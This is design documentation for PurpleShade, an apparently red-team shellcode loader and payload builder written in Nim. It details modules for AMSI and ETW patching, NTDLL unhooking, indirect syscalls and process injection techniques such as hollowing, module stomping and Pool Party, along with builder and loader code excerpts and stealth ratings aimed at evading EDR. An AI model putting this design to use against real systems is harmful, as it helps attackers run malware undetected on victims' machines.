# PurpleShade Architecture - Structure Documentation

This document provides a detailed explanation of PurpleShade's modular architecture, design decisions, and how all the pieces fit together.

## Table of Contents

1. [Architecture Overview](#architecture-overview)
2. [Two-Way Design](#two-way-design)
3. [Module Organization](#module-organization)
4. [Compilation Flow](#compilation-flow)
5. [Self-Replication Mechanism](#self-replication-mechanism)
6. [Conditional Compilation](#conditional-compilation)
7. [Dependency Ordering](#dependency-ordering)
8. [File Descriptions](#file-descriptions)

---

## Architecture Overview

PurpleShade uses a **two-way modular architecture** that solves a critical problem: how to maintain clean, modular code for development while supporting self-replication for payload generation.

### The Problem

**Requirement 1:** Modular development
- 8,000+ lines in one file is unwieldy
- Hard to navigate and maintain
- Difficult to find specific code sections

**Requirement 2:** Self-replication
- Builder must embed its own source code at compile-time
- Uses `staticRead("purpleshade_single.nim")` to read the entire codebase
- Generates payloads by recompiling itself with different flags

**The Conflict:** You can't have both... or can you?

### The Solution: Two-Way Architecture

```
┌──────────────────────────────────────────────────────────────┐
│                    DEVELOPMENT MODE                           │
│         (You work with clean modular files)                   │
└──────────────────────────────────────────────────────────────┘
                            │
                            ├─── purpleshade.nim (orchestrator)
                            │
                            ├─── core/
                            │    ├── types.nim (33 lines)
                            │    ├── constants.nim (48 lines)
                            │    └── api_hashing/
                            │         ├── hash_resolver.nim (300 lines)
                            │         ├── hash_constants.nim (200 lines)
                            │         ├── hash_types.nim (300 lines)
                            │         └── hash_init.nim (300 lines)
                            │
                            ├─── syscalls/
                            │    ├── definitions.nim (1213 lines)
                            │    ├── hwbp_syscalls.nim (253 lines)
                            │    └── exception_dispatcher.nim (349 lines)
                            │
                            ├─── injection/
                            │    ├── callbacks.nim (59 lines)
                            │    ├── process_types.nim (90 lines)
                            │    ├── threadless.nim (298 lines)
                            │    ├── process_hollowing.nim (680 lines)
                            │    ├── module_stomping.nim (764 lines)
                            │    ├── fibers.nim (737 lines)
                            │    ├── carokann_wth.nim (517 lines)
                            │    ├── rwx_hunter.nim (169 lines)
                            │    ├── poolparty.nim (477 lines)
                            │    ├── carokann_poolparty.nim (282 lines)
                            │    ├── workerfactory.nim (733 lines)
                            │    ├── tptimer.nim (varies)
                            │    ├── earlycascade.nim (Shim Engine callback hijack)
                            │    └── transacted_hollowing.nim (NTFS transaction section mapping)
                            │
                            ├─── evasion/
                            │    ├── string_encrypt.nim (term-rewriting macro)
                            │    └── all_evasion.nim (267 lines)
                            │
                            ├─── crypto/
                            │    └── all_crypto.nim (218 lines)
                            │
                            ├─── loader/
                            │    └── execution.nim (2643 lines)
                            │
                            ├─── builder/
                            │    └── all_builder.nim (443 lines)
                            │
                            └─── entry/
                                 ├── dll_exports.nim (31 lines)
                                 └── main.nim (173 lines)
                            │
                            ▼
                  ┌─────────────────────┐
                  │ Compile Development │
                  │ nim c purpleshade.nim│
                  └─────────────────────┘
                            │
                            ▼
                  purpleshade_builder.exe (551KB)

┌──────────────────────────────────────────────────────────────┐
│                  DISTRIBUTION MODE                            │
│       (Builder needs single-file for embedding)               │
└──────────────────────────────────────────────────────────────┘
                            │
                            ▼
                  ┌─────────────────────┐
                  │ python              │
                  │ generate_single.py  │
                  └─────────────────────┘
                            │
                            │ Concatenates all modules
                            ▼
                  purpleshade_single.nim (9,564 lines)
                            │
                            │ staticRead() at compile-time
                            ▼
                  ┌─────────────────────┐
                  │ Builder embeds      │
                  │ entire source       │
                  └─────────────────────┘
                            │
                            │ Recompiles with -d:LOADER
                            ▼
                      payload.exe (159-189KB)
```

## Two-Way Design

### Direction 1: Development → Builder (Modular Compilation)

**When:** During development and testing
**Input:** `purpleshade.nim` + 20 module files
**Process:** Nim's `include` directive (textual substitution)
**Output:** `purpleshade_builder.exe`

```nim
# purpleshade.nim (Main Orchestrator)
import winim/lean
import std/[base64, strformat, strutils, os, times, random, tables, osproc]
import nimcrypto

# Core definitions - always included
include "core/types.nim"         # ← Entire file contents inserted here
include "core/constants.nim"     # ← Entire file contents inserted here

# Syscall implementations
include "syscalls/hwbp_syscalls.nim"
include "syscalls/definitions.nim"
include "syscalls/exception_dispatcher.nim"

# Injection techniques
include "injection/callbacks.nim"
include "injection/process_types.nim"
include "injection/threadless.nim"
include "injection/process_hollowing.nim"
include "injection/module_stomping.nim"
include "injection/fibers.nim"
include "injection/carokann_wth.nim"
include "injection/earlycascade.nim"
include "injection/transacted_hollowing.nim"

# String encryption (must be first - term-rewriting macro)
include "evasion/string_encrypt.nim"

# Evasion, crypto, loader, builder, entry
include "evasion/all_evasion.nim"
include "crypto/all_crypto.nim"
include "loader/execution.nim"
include "builder/all_builder.nim"
include "entry/dll_exports.nim"
include "entry/main.nim"
```

**Result:** The Nim compiler sees one giant file (just like the old `purpleshade_single.nim`), but you only edited small, focused modules.

### Direction 2: Modules → Single File (Regeneration)

**When:** Before building payloads (self-replication requirement)
**Input:** All 20 module files
**Process:** Python script concatenates files
**Output:** `purpleshade_single.nim` (9,564 lines)

```python
# generate_single.py
HEADER = '''##[
  PurpleShade - Single-File EDR Evasion Framework
  ...
]##

import winim/lean
import std/[base64, strformat, strutils, os, times, random, tables, osproc]
import nimcrypto
'''

MODULES = [
    "core/types.nim",
    "core/constants.nim",
    "injection/process_types.nim",
    "syscalls/definitions.nim",
    # ... all 20 modules in dependency order
]

def generate():
    output = HEADER
    for module in MODULES:
        with open(module, "r") as f:
            output += f.read() + "\n\n"

    with open("purpleshade_single.nim", "w") as f:
        f.write(output)
```

**Why?** The builder needs to embed the entire source code:

```nim
# In builder/all_builder.nim
const EMBEDDED_SOURCE = staticRead("../purpleshade_single.nim")  # ← Reads 8,000 lines at compile-time

proc buildPayload(config: Config) =
  # Embed source code + your shellcode + feature flags
  let source = EMBEDDED_SOURCE
    .replace("##SHELLCODE##", config.shellcodeBase64)
    .replace("##DOMAIN##", config.domain)

  # Write temporary file
  writeFile("temp_payload.nim", source)

  # Compile as loader (not builder)
  exec(&"nim c -d:LOADER -d:indirectSyscalls temp_payload.nim")
```

## Module Organization

### Core Modules (Always Included)

**`core/types.nim`** (33 lines)
- Embedded payload data structures
- `EmbeddedPayload` type
- Constants for loader mode

**`core/constants.nim`** (48 lines)
- **Critical:** All compile-time feature flags
- Each flag controls conditional compilation
- Examples:
  ```nim
  const USE_INDIRECT_SYSCALLS = defined(indirectSyscalls)
  const USE_CARO_KANN = defined(caroKann)
  const USE_AMSI_BYPASS = defined(amsiPatch)
  const USE_IAT_HASHING = defined(iatHashing)
  ```

### API Hashing Modules (Conditional)

**`core/api_hashing/hash_resolver.nim`** (~300 lines)
- DJB2 hash algorithm implementation
- PEB walking via inline assembly (x64)
- Export table parsing
- Function resolution by hash
- Wrapped in:
  ```nim
  when USE_IAT_HASHING:
    # ... all hash resolver code
  ```

**`core/api_hashing/hash_constants.nim`** (~200 lines)
- Pre-computed DJB2 hashes for 50+ Windows APIs
- DLL name hashes (KERNEL32, NTDLL, AMSI, etc.)
- Function name hashes (VirtualAlloc, CreateThread, etc.)
- Examples:
  ```nim
  const HASH_KERNEL32* = 0x6DDB9555'u32  # KERNEL32.DLL
  const HASH_VirtualAlloc* = 0x382C0F97'u32
  const HASH_CreateThread* = 0x7F08F451'u32
  ```

**`core/api_hashing/hash_types.nim`** (~300 lines)
- Type-safe function pointer definitions
- All Windows API signatures as Nim proc types
- Examples:
  ```nim
  type
    VirtualAllocFunc* = proc(lpAddress: LPVOID, dwSize: SIZE_T,
                             flAllocationType: DWORD, flProtect: DWORD): LPVOID {.stdcall.}
  ```

**`core/api_hashing/hash_init.nim`** (~300 lines)
- API cache initialization
- Conditional resolution based on enabled techniques
- Type-safe getters for each API
- Examples:
  ```nim
  proc initApiHashing*() =
    apiCache[HASH_VirtualAlloc] = resolveApiByHash(HASH_KERNEL32, HASH_VirtualAlloc)
    when USE_FIBERS:
      apiCache[HASH_CreateFiber] = resolveApiByHash(HASH_KERNEL32, HASH_CreateFiber)

  proc getVirtualAlloc*(): VirtualAllocFunc =
    return cast[VirtualAllocFunc](apiCache[HASH_VirtualAlloc])
  ```

**Integration Pattern:**
All modules using GetProcAddress must support IAT hashing:
```nim
when defined(iatHashing):
  let pFunc = getSleep()
else:
  let pFunc = cast[SleepFunc](GetProcAddress(GetModuleHandleA("kernel32.dll"), "Sleep"))
```

### Syscall Modules (Conditional)

**`syscalls/definitions.nim`** (1213 lines)
- Hell's Gate (direct syscalls)
- Halo's Gate (indirect syscalls)
- Freshy Calls (trampoline-based)
- Syscall resolution and execution
- **Conditional Syscall Initialization (v59-v60+)**:
  - Only initializes syscalls that are actually used by the chosen technique
  - Achieved 15-83% reduction in syscall overhead across all techniques
  - Uses compile-time `when` conditionals for zero runtime overhead
  - Example:
    ```nim
    when USE_CARO_KANN:
      initializeSyscall("NtProtectVirtualMemory")  # Only if Caro-Kann enabled

    when USE_RWX_HUNT:
      initializeSyscall("NtQueryVirtualMemory")  # Only if RWX Hunter enabled
    ```
- Wrapped in:
  ```nim
  when USE_DIRECT_SYSCALLS or USE_INDIRECT_SYSCALLS:
    # ... all syscall code
  ```

**`syscalls/hwbp_syscalls.nim`** (253 lines)
- Hardware breakpoint syscall dispatch (DR0 + VEH)
- Two-stage VEH handler (INT 3 → DR0 breakpoint → syscall;ret redirect)
- No `syscall` instruction in loader code
- Wrapped in:
  ```nim
  when USE_HWBP_SYSCALLS:
    # ... HWBP syscall code
  ```

**`syscalls/exception_dispatcher.nim`** (349 lines)
- KiUserExceptionDispatcher bypass
- Hardware breakpoint hooking
- Wrapped in:
  ```nim
  when USE_EXCEPTION_DISPATCHER:
    # ... exception dispatcher code
  ```

### Injection Modules (Conditional)

**`injection/process_types.nim`** (90 lines)
- Process and thread structures
- Used by hollowing, WTH, Caro-Kann remote

**`injection/callbacks.nim`** (59 lines)
- EnumDisplayMonitors callback execution
- EnumFontFamilies callback execution
- EnumSystemLocales callback execution
- Wrapped in:
  ```nim
  when USE_ENUM_MONITORS or USE_ENUM_FONTS or USE_ENUM_LOCALES:
    # ... callback code
  ```

**`injection/threadless.nim`** (298 lines)
- Threadless injection technique
- Export hooking + trigger wait

**`injection/process_hollowing.nim`** (680 lines)
- Process hollowing implementation
- Write to entry point

**`injection/transacted_hollowing.nim`**
- NTFS transaction-based section mapping injection
- Shellcode written to transacted file, section created, transaction rolled back (file disappears)
- Shellcode staged via section mapping, copied to RX allocation in target
- PEB parsing + 12-byte jump stub at entry point
- Compatible with all syscall modes, PPID spoofing, BNDM

**`injection/module_stomping.nim`** (764 lines)
- Module stomping implementation
- Map DLL, stomp entry point

**`injection/fibers.nim`** (737 lines)
- Windows Fibers execution
- User-mode threading (EDR blind spot)

**`injection/carokann_wth.nim`** (517 lines)
- Caro-Kann two-stage injection
- Waiting Thread Hijacking (WTH)
- Combined WTH + Caro-Kann

**`injection/rwx_hunter.nim`** (169 lines)
- RWX memory hunting injection
- Finds existing RWX regions instead of allocating new ones
- Evades EDR monitoring for new RWX allocations
- Scans all processes with matching name to find one with RWX region
- Wrapped in:
  ```nim
  when USE_RWX_HUNT:
    # ... RWX hunting code
  ```

**`injection/poolparty.nim`** (477 lines)
- Pool Party TP_WAIT thread pool injection
- Based on SafeBreach Black Hat EU 2023 research
- Uses IoCompletion port handle hijacking
- Creates TP_WAIT objects for callback execution
- Three-mode syscall support (indirect/direct/WinAPI)
- Key syscalls: NtQueryInformationProcess, NtDuplicateObject, NtQueryObject, NtAssociateWaitCompletionPacket
- Wrapped in:
  ```nim
  when USE_POOL_PARTY_WAIT:
    # ... Pool Party TP_WAIT code
  ```

**`injection/carokann_poolparty.nim`** (282 lines)
- Pool Party + Caro-Kann memory scan evasion integration
- XOR encryption with delayed decryption
- 128-byte x64 assembly decryptor stub
- EGG patching for runtime address resolution
- Stub workflow: Sleep → XOR decrypt → Execute → Infinite loop (CoE)
- Wrapped in:
  ```nim
  when USE_POOL_PARTY_WAIT and USE_CARO_KANN:
    # ... Pool Party + Caro-Kann integration
  ```

**`injection/workerfactory.nim`** (733 lines)
- Worker Factory TP_WORK thread pool injection ✅ **STABLE**
- Uses work queue manipulation instead of StartRoutine overwrite
- Does NOT destroy ntdll code (unlike old v51 method)
- Creates FULL_TP_WORK callback structure with thread pool work items
- Reads TP_POOL structure from target process (via StartParameter field)
- Manipulates task queue linked list (Flink/Blink pointers) to insert work item
- Finds WorkerFactory handles via NtQueryInformationProcess + NtQueryObject
- Three-mode syscall support (indirect/direct/WinAPI)
- Key syscalls: NtQueryInformationProcess, NtQueryObject, NtDuplicateObject, ReadProcessMemory, WriteProcessMemory
- Same CoE limitation as TP_WAIT: persistent payloads (beacons) work perfectly, short-lived payloads crash host
- Compatible with Caro-Kann and RWX Hunter for ultimate stealth (9.5/10)
- Wrapped in:
  ```nim
  when USE_WORKER_FACTORY:
    # ... Worker Factory TP_WORK code
  ```

**`injection/tptimer.nim`** (lines vary)
- TP Timer thread pool injection technique
- Timer-based callback execution

### Evasion Modules

**`evasion/string_encrypt.nim`** — Compile-time string encryption
- Nim term-rewriting macro that XOR-encrypts ALL string literals at compile time
- MUST be the first `include` (before any other modules) so the macro intercepts all strings
- Uses `when defined(stringEncrypt):` directly (not `USE_STRING_ENCRYPTION`) because it loads before `core/constants.nim`
- Per-string unique keys rotated via FNV-1 hash, seeded from `CompileDate & CompileTime`
- Strings ≤2 chars are skipped to avoid breaking `strformat` `static[string]` parameters
- `{.noinline.}` decryption proc prevents code bloat from inlining per-string

**`evasion/all_evasion.nim`** (~350 lines)
- AMSI bypass (AmsiScanBuffer patching)
- ETW patching suite:
  - `patchEtw()` - EtwEventWrite (basic, `--etw-patch`)
  - `patchEtwFull()` - EtwEventWriteFull (`--etw-full-patch`)
  - `patchNtTraceEvent()` - NtTraceEvent syscall-level (`--etw-ti-disable`)
  - `patchEtwNotificationRegister()` - Block new ETW listeners (`--etw-ti-disable`)
  - `patchEtwEventWriteEx()` - Extended ETW function (`--trace-blind`)
  - `patchEtwEventWriteTransfer()` - Activity correlation (`--trace-blind`)
- NTDLL unhooking (fresh NTDLL restoration)
- API hammering (sleep obfuscation)
- Anti-debug checks
- Anti-VM detection
- Guardrails (domain/username/hostname validation)

Each wrapped in conditional compilation:
```nim
when USE_AMSI_BYPASS:
  proc patchAmsi() = ...

when USE_ETW_BYPASS:
  proc patchEtw() = ...

when USE_ETW_FULL_PATCH:
  proc patchEtwFull() = ...

when USE_ETW_TI_DISABLE:
  proc patchNtTraceEvent() = ...
  proc patchEtwNotificationRegister() = ...

when USE_TRACE_BLIND:
  proc patchEtwEventWriteEx() = ...
  proc patchEtwEventWriteTransfer() = ...
```

### Crypto Module

**`crypto/all_crypto.nim`** (218 lines)
- AES-256-CTR encryption/decryption
- RC4 encryption/decryption
- XOR encryption/decryption
- Word encoding/decoding

**`crypto/carokann_inline.nim`** (484 lines) ⚠️ EXPERIMENTAL
- Runtime polymorphic XOR32 decryption stub generator
- Caro-Inline (polymorphic) variant of Caro-Kann memory scan evasion
- Generates unique stub every execution (defeats YARA signatures)
- DWORD-aligned XOR32 encryption (vs single-byte XOR in static Caro-Kann)
- **Two-stage memory layout:**
  - Stage 1: RW memory with XOR32-encrypted shellcode
  - Stage 2: RX memory with polymorphic decryptor stub (176-244 bytes, varies)
- **Stub components:**
  - Random NOP sled (0-32 bytes)
  - Random garbage instructions (0-16 bytes)
  - Random stack frame (0x20-0x80 bytes)
  - Configurable sleep delay (default: 10000ms)
  - XOR32 decryption loop (DWORD-aligned for performance)
  - Memory protection change (RW → RX)
  - Jump to decrypted shellcode
- **Compatible with:** 17 technique combinations (see CARO_INLINE_TECHNIQUES.md)
- **Advantages:**
  - Runtime polymorphism (unique signature per execution)
  - Module stomping compatible (static Caro-Kann is not)
  - No RWX memory (RW + RX separate allocations)
- **Testing status:** Not fully tested across all combinations
- **Wrapped in:**
  ```nim
  when USE_CARO_INLINE:
    # ... Caro-Inline code
  ```

### Loader Module

**`loader/execution.nim`** (2,643 lines - largest module)
- Main payload execution logic
- Orchestrates all techniques
- Handles local vs remote injection
- Caro-Kann logic
- Callback execution
- Fibers execution
- Only compiled when `-d:LOADER` is set

### Builder Module

**`builder/all_builder.nim`** (443 lines)
- CLI argument parsing
- Payload generation logic
- Self-replication implementation
- Feature flag assembly
- **Only compiled when `-d:LOADER` is NOT set** (default)

### Entry Modules

**`entry/dll_exports.nim`** (31 lines)
- DLL export function definitions
- `Run()` export (default)
- Custom export names supported

**`entry/main.nim`** (173 lines)
- Main entry point
- Switches between builder and loader mode:
  ```nim
  when not defined(LOADER):
    # Builder mode (default)
    parseCLI()
    buildPayload()
  else:
    # Loader mode (payload)
    executePayload()
  ```

## Compilation Flow

### Development Compilation (Modular → Builder)

```bash
nim c -d:release -d:strip --opt:size --passL:-s -o:purpleshade_builder.exe purpleshade.nim
```

**What happens:**
1. Nim reads `purpleshade.nim`
2. Sees `include "core/types.nim"`
3. **Textually substitutes** entire contents of `core/types.nim`
4. Sees `include "core/constants.nim"`
5. **Textually substitutes** entire contents of `core/constants.nim`
6. ... repeats for all 20 modules
7. Compiles the result as if it were one giant file
8. Produces `purpleshade_builder.exe` (551KB)

**No `-d:LOADER` flag** = Builder mode (default)

### Payload Compilation (Builder → Payload)

```bash
./purpleshade_builder.exe build -i calc.bin -o payload.exe --indirect-syscalls --caro-kann
```

**What the builder does:**
1. Reads `EMBEDDED_SOURCE` (entire `purpleshade_single.nim` embedded at compile-time)
2. Reads `calc.bin` shellcode (276 bytes)
3. Generates compile flags:
   ```nim
   compileFlags = "-d:LOADER -d:indirectSyscalls -d:caroKann"
   ```
4. Writes temporary file:
   ```nim
   writeFile("temp_payload.nim", EMBEDDED_SOURCE)
   ```
5. Compiles payload:
   ```nim
   exec(&"nim c -d:release {compileFlags} -o:payload.exe temp_payload.nim")
   ```
6. **With `-d:LOADER` flag** = Loader mode
   - Builder code excluded
   - Loader code included
   - Only requested features compiled in

**Result:** `payload.exe` (189KB with Caro-Kann + indirect syscalls)

## Self-Replication Mechanism

The self-replication process is the **core reason** we need both modular and single-file architectures:

### Step 1: Embed Source at Compile-Time

```nim
# In builder/all_builder.nim
const EMBEDDED_SOURCE = staticRead("../purpleshade_single.nim")
```

**`staticRead()`** is a **compile-time function** that:
- Reads the file during compilation (not runtime)
- Embeds the entire 8,018-line file as a string constant
- Path is relative to the file containing `staticRead()` (hence `../`)

### Step 2: Generate Payload at Runtime

```nim
proc buildPayload(config: Config) =
  echo "[*] PurpleShade Builder"

  # 1. Read shellcode
  let shellcode = readFile(config.inputFile)
  echo &"[+] Loaded shellcode: {shellcode.len} bytes"

  # 2. Assemble compile flags
  var compileFlags = "-d:LOADER -d:release -d:strip --opt:size --passL:-s"

  if config.useIndirectSyscalls:
    compileFlags.add(" -d:indirectSyscalls")
  if config.useCaroKann:
    compileFlags.add(" -d:caroKann")
  # ... all feature flags

  # 3. Embed configuration as constants
  compileFlags.add(&" -d:EMBEDDED_SHELLCODE=\"{shellcode.encode()}\"")
  compileFlags.add(&" -d:TARGET_DOMAIN=\"{config.domain}\"")
  # ... all config values

  # 4. Write source to temp file
  let tempSource = "temp_payload_" & $getTime().toUnix() & ".nim"
  writeFile(tempSource, EMBEDDED_SOURCE)

  # 5. Compile payload
  let compileCmd = &"nim c {compileFlags} -o:{config.outputFile} {tempSource}"
  echo "[*] Compiling payload..."
  let exitCode = execCmd(compileCmd)

  if exitCode == 0:
    echo &"[+] Payload created: {config.outputFile}"
  else:
    echo "[!] Compilation failed"
```

### Step 3: Payload Executes

```nim
# In loader/execution.nim (only compiled when -d:LOADER is set)
when defined(LOADER):
  proc executePayload() =
    # 1. Decode embedded shellcode
    const shellcodeBase64 = static: EMBEDDED_SHELLCODE  # ← From compile flag
    let shellcode = decode(shellcodeBase64)

    # 2. Check guardrails
    when USE_GUARDRAILS:
      const targetDomain = static: TARGET_DOMAIN  # ← From compile flag
      if getenv("USERDOMAIN") != targetDomain:
        quit()

    # 3. Initialize syscalls
    when USE_INDIRECT_SYSCALLS:
      initIndirectSyscalls()

    # 4. Execute shellcode
    when USE_CARO_KANN:
      executeCaroKann(shellcode)
    else:
      executeNormal(shellcode)
```

## Conditional Compilation

**All features are optional** and controlled by compile-time flags:

### Flag Definition

```nim
# In core/constants.nim
const USE_INDIRECT_SYSCALLS = defined(indirectSyscalls)
const USE_CARO_KANN = defined(caroKann)
const USE_AMSI_BYPASS = defined(amsiPatch)
```

### Flag Usage

```nim
# In syscalls/definitions.nim
when USE_INDIRECT_SYSCALLS:
  # This entire block is REMOVED from binary if flag not set
  proc resolveIndirectSyscalls() = ...
  proc NtAllocateVirtualMemory() = ...
  # ... 999 lines of syscall code

# In loader/execution.nim
proc executePayload() =
  when USE_INDIRECT_SYSCALLS:
    initIndirectSyscalls()  # ← Only exists if flag set

  when USE_CARO_KANN:
    executeCaroKann()       # ← Only exists if flag set
  else:
    executeNormal()
```

### Binary Size Impact

**Example: Minimal payload (no flags)**
```bash
./purpleshade_builder.exe build -i calc.bin -o minimal.exe
```
- Size: ~50KB
- Includes: Basic execution, no evasion

**Example: Full evasion payload**
```bash
./purpleshade_builder.exe build -i calc.bin -o full.exe \
  --indirect-syscalls --caro-kann --amsi-patch --etw-patch --unhook
```
- Size: ~189KB
- Includes: All requested features, nothing else

**Result:** You only pay (in binary size) for what you use!

## Dependency Ordering

The order of `include` statements matters because Nim processes files top-to-bottom:

### Correct Order (purpleshade.nim)

```nim
# 1. Core - Always first (defines types and constants used everywhere)
include "core/types.nim"
include "core/constants.nim"

# 2. Process types - Needed by injection techniques
include "injection/process_types.nim"

# 3. Syscalls - Needed by injection and loader
include "syscalls/hwbp_syscalls.nim"
include "syscalls/definitions.nim"
include "syscalls/exception_dispatcher.nim"

# 4. Callbacks - Standalone, but uses syscalls if enabled
include "injection/callbacks.nim"

# 5. Threadless - Standalone
include "injection/threadless.nim"

# 0. String encryption - MUST be first (term-rewriting macro)
include "evasion/string_encrypt.nim"

# 6. Evasion - Uses syscalls if enabled
include "evasion/all_evasion.nim"

# 7. Crypto - Standalone
include "crypto/all_crypto.nim"

# 8. Injection techniques - Use syscalls, types, crypto
include "injection/process_hollowing.nim"
include "injection/module_stomping.nim"
include "injection/fibers.nim"
include "injection/carokann_wth.nim"
include "injection/poolparty.nim"
include "injection/carokann_poolparty.nim"
include "injection/workerfactory.nim"
include "injection/tptimer.nim"

# 9. Loader - Uses everything above (rwx_hunter.nim is conditionally compiled within loader)
include "loader/execution.nim"

# 10. Builder - Uses types and constants
include "builder/all_builder.nim"

# 11. Entry points - Uses loader or builder
include "entry/dll_exports.nim"
include "entry/main.nim"
```

### Why This Order?

**Dependencies flow downward:**
```
types.nim
  ↓
constants.nim
  ↓
process_types.nim ──┐
  ↓                  ↓
syscalls ──────────► injection techniques ──┐
  ↓                                          ↓
evasion ──────────────────────────────────► loader
  ↓                                          ↑
crypto ────────────────────────────────────┘
  ↓
builder
  ↓
entry
```

**If you violate this order:**
```nim
# WRONG - will fail to compile
include "loader/execution.nim"    # ← Uses types/syscalls/crypto
include "core/types.nim"          # ← Defined too late!
include "syscalls/definitions.nim" # ← Defined too late!
```

**Error:** `Error: undeclared identifier: 'SyscallInfo'`

## File Descriptions

### Main Orchestrator

**`purpleshade.nim`** (81 lines)
- **Purpose:** Main entry point for modular compilation
- **Contains:** Import statements + include directives
- **When to edit:** Adding new modules, changing include order
- **Compiles to:** `purpleshade_builder.exe`

### Generation Script

**`generate_single.py`** (86 lines)
- **Purpose:** Concatenate all modules into single file
- **Input:** All 20 module files
- **Output:** `purpleshade_single.nim` (9,564 lines)
- **When to run:** Before building payloads (self-replication requirement)
- **Language:** Python 3 (to avoid AV false positives on Nim executables)

### Generated Single File

**`purpleshade_single.nim`** (9,564 lines - auto-generated)
- **Purpose:** Single-file version for builder embedding
- **Source:** Generated by `generate_single.py`
- **Used by:** Builder's `staticRead()` at compile-time
- **DO NOT EDIT DIRECTLY:** Changes will be overwritten by `generate_single.py`

### Alternative Nim Generator (Optional)

**`generate_single.nim`** (93 lines)
- **Purpose:** Same as `generate_single.py` but in Nim
- **Status:** Abandoned (Windows Defender false positives)
- **Recommendation:** Use `generate_single.py` instead

## Feature Combinations

### How Combinations Work in the Modular Structure

When you build a payload with multiple features (e.g., `--caro-kann --module-stomping --indirect-syscalls`), the combination logic is handled in **`loader/execution.nim`**.

#### The Combination Flow

**1. CLI Flags → Compile Defines**

```bash
./purpleshade_builder.exe build -i calc.bin -o payload.exe \
  --caro-kann \
  --module-stomping \
  --indirect-syscalls
```

Becomes:
```nim
nim c -d:LOADER -d:caroKann -d:moduleStomping -d:indirectSyscalls payload.nim
```

**2. Defines → Boolean Constants**

In `core/constants.nim`:
```nim
const USE_CARO_KANN = defined(caroKann)           # true
const USE_MODULE_STOMPING = defined(moduleStomping) # true
const USE_INDIRECT_SYSCALLS = defined(indirectSyscalls) # true
```

**3. Loader Checks Combinations**

In `loader/execution.nim`:
```nim
proc executePayload() =
  # Initialize syscalls (orthogonal - happens first)
  when USE_INDIRECT_SYSCALLS:
    initIndirectSyscalls()

  # Choose injection technique (hierarchical - check combinations)
  when USE_MODULE_STOMPING and USE_CARO_KANN:
    # DUAL COMBO: Module Stomping + Caro-Kann
    moduleStompWithCaroKann()
  elif USE_MODULE_STOMPING:
    # SINGLE: Module Stomping only
    moduleStomp()
  elif USE_CARO_KANN:
    # SINGLE: Caro-Kann only
    caroKann()
  else:
    # Plain execution
    executePlain()
```

### Combination Types

#### Type 1: Hierarchical (Priority-Based)

**Most complex combination checked first**, falling back to simpler:

```nim
when USE_FIBERS:
  when USE_MODULE_STOMPING and USE_CARO_KANN:
    # Priority 1: TRIPLE COMBO (ultimate stealth)
    fibersModuleStompCaroKann()
  elif USE_MODULE_STOMPING:
    # Priority 2: DUAL COMBO
    fibersModuleStomp()
  elif USE_CARO_KANN:
    # Priority 3: DUAL COMBO
    fibersCaroKann()
  else:
    # Priority 4: SINGLE
    fibersPlain()
```

**Why?** Each level adds more stealth:
- Fibers: 7/10 (user-mode threading)
- Fibers + Stomping: 9/10 (+ DLL attribution)
- Fibers + Caro-Kann: 9.5/10 (+ encrypted during scan)
- **Fibers + Stomping + Caro-Kann: 11.5/10** (ALL techniques!)

#### Type 2: Orthogonal (Independent)

**Features that work independently**, checked separately:

```nim
# Syscalls are orthogonal to injection techniques
when USE_INDIRECT_SYSCALLS:
  initIndirectSyscalls()  # Initialize FIRST

# Then choose injection (uses syscalls if available)
when USE_MODULE_STOMPING:
  moduleStomp()  # Will use syscalls if initialized
```

**Examples:**
- Syscalls (method for API calls)
- AMSI/ETW patching (evasion, applies early)
- PPID spoofing (process spawning, applies early)

#### Type 3: Mutual Exclusion (Only One)

**Features that conflict**, using `elif`:

```nim
when USE_AES_ENCRYPT:
  shellcode = aesDecrypt(shellcode)
elif USE_RC4_ENCRYPT:
  shellcode = rc4Decrypt(shellcode)
elif USE_XOR_ENCRYPT:
  shellcode = xorDecrypt(shellcode)
else:
  # No encryption
```

**Examples:**
- Encryption methods (AES, RC4, XOR, Word)
- Syscall methods (Direct, Indirect, Exception Dispatcher)

#### Type 4: Dependent (Requires Another)

**Features that need another enabled**:

```nim
when USE_CARO_KANN:
  when defined(injectProcess) or defined(spawnProcess):
    # Remote Caro-Kann (requires remote injection)
    caroKannRemote()
  else:
    # Local Caro-Kann
    caroKannLocal()
```

**Examples:**
- Caro-Kann remote (requires remote injection)
- WTH (requires remote injection)
- Threadless (requires remote injection)

### Real Example: Caro-Kann + Module Stomping

**Command:**
```bash
./purpleshade_builder.exe build -i calc.bin -o payload.exe \
  --caro-kann --module-stomping --indirect-syscalls
```

**What happens in loader/execution.nim:**

```nim
proc executePayload() =
  # 1. Initialize syscalls (orthogonal)
  when USE_INDIRECT_SYSCALLS:
    initIndirectSyscalls()
    # Result: NtAllocateVirtualMemory, NtProtectVirtualMemory ready

  # 2. Decode shellcode
  let shellcode = decodeShellcode()

  # 3. Check combination (hierarchical)
  when USE_MODULE_STOMPING and USE_CARO_KANN:
    echo "[*] Module Stomping + Caro-Kann mode (10/10 stealth)"

    # Step A: Map combase.dll into memory
    let dllBase = mapModule("combase.dll")

    # Step B: Find export for stomping
    let exportAddr = getExportAddress(dllBase, "DllGetClassObject")

    # Step C: XOR encrypt shellcode
    let xorKey = generateRandomKey()
    let encrypted = xorEncrypt(shellcode, xorKey)

    # Step D: Write ENCRYPTED shellcode to DLL export (RW memory)
    writeMemory(exportAddr, encrypted)  # Uses syscalls if enabled

    # Step E: Write Caro-Kann decryptor stub (RX memory)
    let stubAddr = allocateStub()  # Uses syscalls if enabled
    writeCaroKannStub(stubAddr, exportAddr, xorKey)

    # Step F: Sleep 10 seconds (kernel memory scan happens here)
    Sleep(10000)

    # Step G: Stub wakes, decrypts shellcode, changes to RX, executes
```

**Result:**
- ✅ Shellcode from combase.dll (legitimate DLL)
- ✅ Encrypted during scan (RW memory, not executable)
- ✅ No RWX memory (evades kernel scans)
- ✅ Indirect syscalls (no EDR hooks)

**Stealth: 10/10**

### Real Example: Pool Party + Caro-Kann

**Command:**
```bash
./purpleshade_builder.exe build -i calc.bin -o payload.exe \
  --pool-party-wait --caro-kann --indirect-syscalls --inject-process explorer.exe
```

**What happens in loader/execution.nim:**

```nim
proc executePayload() =
  # 1. Initialize syscalls (orthogonal)
  when USE_INDIRECT_SYSCALLS:
    initIndirectSyscalls()
    # Result: 10 syscalls including NtAssociateWaitCompletionPacket (SSN 0x90)

  # 2. Decode shellcode
  let shellcode = decodeShellcode()

  # 3. Check combination (hierarchical)
  when USE_POOL_PARTY_WAIT and USE_CARO_KANN:
    echo "[*] Pool Party TP_WAIT + Caro-Kann mode (10/10 stealth)"

    # Step A: XOR encrypt shellcode with random key
    let xorKey = generateRandomKey()
